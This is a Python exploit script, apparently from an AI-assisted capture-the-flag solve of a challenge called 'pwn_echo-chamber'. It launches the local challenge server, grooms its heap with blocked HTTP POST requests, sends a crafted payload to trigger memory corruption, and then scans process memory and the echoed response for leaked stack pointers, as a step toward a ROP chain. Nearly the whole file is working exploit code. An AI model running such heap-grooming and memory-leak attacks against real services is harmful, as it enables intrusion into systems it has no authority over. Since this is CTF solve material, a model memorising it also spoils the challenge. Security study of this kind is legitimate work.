#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import re
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
P9_PATH = ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py"
P5_PATH = ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py"


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p9 = load("p9", P9_PATH)
p5 = load("p5", P5_PATH)


def u64(buf: bytes) -> int:
    return struct.unpack("<Q", buf)[0]


def request_new_worker_tagged(i: int, length: int = 0x320) -> socket.socket:
    s = p9.connect()
    # Unique path and first body byte make the blocked frame easy to identify in
    # /proc diagnostics without changing the allocation shape materially.
    s.sendall(f"POST /N52_{i:02d} HTTP/1.1\r\nContent-Length: {length+i}\r\n\r\nZ".encode())
    return s


def main() -> int:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    heap_base = int(os.environ.get("ECHO_HEAP_BASE", "0x55555555a000"), 0)
    with tempfile.TemporaryDirectory(prefix="echo-p52state-") as td:
        rd = Path(td)
        p9.write_copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p9.TUNABLES
        proc = subprocess.Popen(
            ["./chal"],
            cwd=rd,
            env=env,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
            start_new_session=True,
        )
        socks: list[socket.socket] = []
        try:
            p9.wait_server(proc)
            p9.prespawn()

            hb = heap_base
            source_body = hb + 0x2740
            victim_body = source_body + p9.SOURCE_TO_VICTIM
            print(f"heap={hb:#x} source={source_body:#x} victim={victim_body:#x}", flush=True)

            source = p9.blocked_post("/SRC23", -1, p9.SRC_MARKER)
            socks.append(source)
            time.sleep(0.03)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLA{i}", 0x400, b"A"))
                time.sleep(0.005)
            victim = p9.blocked_post("/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME)
            socks.append(victim)
            time.sleep(0.03)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLB{i}", 0x400, b"B"))
                time.sleep(0.005)
            trigger = p9.two_header_trigger()
            socks.append(trigger)
            time.sleep(0.05)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLC{i}", 0x400, b"C"))
                time.sleep(0.005)
            time.sleep(0.2)

            payload = p9.build_payload(source_body, victim_body)
            source.sendall(payload[len(p9.SRC_MARKER) :])
            time.sleep(0.05)
            trigger.sendall(b"\r\n")
            trig = p9.recv_until(trigger, b"Try Harder.\n", limit=0x1000)
            print(f"trigger_ok={b'Try Harder.' in trig} len={len(trig)}", flush=True)
            if proc.poll() is not None:
                raise RuntimeError(proc.stderr.read().decode(errors="replace"))

            new_socks = []
            for i in range(6):
                s = request_new_worker_tagged(i)
                socks.append(s)
                new_socks.append(s)
                time.sleep(0.03)
            time.sleep(0.4)

            maps = p5.parse_maps(proc.pid)
            chal_base = p5.base_for(maps, "/chal")
            frames = p5.readn_frames(proc.pid, chal_base)
            print("readn frames:")
            for fr in sorted(frames, key=lambda x: int(x["data"])):
                data = int(fr["data"])
                rbp = int(fr["rbp"])
                length = int(fr["length"])
                nread = int(fr["nread"])
                fd = int(fr["fd"])
                mp = p5.mapping_for(maps, data)
                rel = data - victim_body
                print(
                    f"  fd={fd:02d} len={length:#x} nread={nread:#x} "
                    f"data={data:#x} rel_victim={rel:#x} rbp={rbp:#x} "
                    f"data_slot={int(fr['data_slot']):#x} map={mp.line if mp else '?'}"
                )

            blob = p9.read_mem(proc.pid, hb, 0x9000)
            print("helper chunks inside victim:")
            for off in range(0, len(blob) - 0x40, 0x10):
                if u64(blob[off + 8 : off + 16]) == 0x121:
                    val = u64(blob[off + 0x30 : off + 0x38])
                    if victim_body <= hb + off < victim_body + p9.VICTIM_LEN:
                        print(f"  hdr={hb+off:#x} body_off={hb+off-victim_body:#x} stack_ptr={val:#x} data_slot={val-0x28e0:#x}")

            for needle in [b"/N52_00", b"/N52_01", b"/N52_02", b"/N52_03", b"/N52_04", b"/N52_05"]:
                hits = p5.find_bytes(proc.pid, needle)
                print(f"needle {needle!r}: " + ", ".join(f"{h:#x}" for h in hits[:8]))

            victim.sendall(b"D" * (p9.VICTIM_LEN - p9.VICTIM_PRIME))
            resp = p9.recv_response(victim, timeout=5)
            body = resp.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in resp else b""
            print(f"victim_echo_len={len(body):#x}")
            hits = p9.scan_stack_ptrs(body)
            for off, val in hits:
                print(f"  echo stack body+{off:#x}: {val:#x} data_slot={val-0x28e0:#x}")

            return 0
        finally:
            for s in socks:
                try:
                    s.close()
                except OSError:
                    pass
            if proc.poll() is None:
                try:
                    os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError:
                    pass
                try:
                    proc.wait(timeout=1)
                except subprocess.TimeoutExpired:
                    pass


if __name__ == "__main__":
    raise SystemExit(main())
